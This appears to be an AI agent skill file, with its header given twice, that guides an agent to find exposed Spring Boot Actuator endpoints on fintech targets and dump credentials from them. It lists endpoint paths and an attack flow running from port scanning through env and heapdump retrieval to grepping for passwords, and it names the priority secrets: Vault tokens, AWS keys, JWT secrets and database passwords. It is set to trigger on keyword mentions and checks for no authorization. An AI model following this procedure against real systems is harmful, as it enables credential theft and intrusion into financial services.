---
name: fintech-actuator-dump
description: Discover and dump Spring Boot Actuator endpoints (env, heapdump, mappings) for credential extraction. Use when the user mentions actuator, heapdump, Spring Boot, env dump, or /actuator.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: fintech-actuator-dump
description: Discover and dump Spring Boot Actuator endpoints (env, heapdump, mappings) for credential extraction. Use when the user mentions actuator, heapdump, Spring Boot, env dump, or /actuator.
---

# Fintech Actuator Dump

## Endpoints to probe
```
/actuator /actuator/env /actuator/health /actuator/info
/actuator/mappings /actuator/beans /actuator/configprops
/actuator/heapdump /actuator/prometheus /actuator/metrics
/manage /manage/health /manage/env
```

## Attack flow
1. Scan target ports (8080, 8443, 80, 443) for actuator paths
2. `/actuator/env` → DB passwords, API keys, JWT secrets in env vars
3. `/actuator/mappings` → all REST endpoints mapped
4. `/actuator/heapdump` → download JVM heap, extract with `strings | grep password`
5. `/actuator/prometheus` → microservice URIs, IDOR patterns

## Priority extraction from env
```
spring.datasource.password
VAULT_TOKEN
AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY
JWT_SECRET / JWT_PASSPHRASE
REDIS_PASSWORD
```

## Heapdump analysis
```bash
strings heapdump | grep -i "password\|secret\|token\|jdbc" | sort -u
# Or use Eclipse MAT / jhat for structured analysis
```
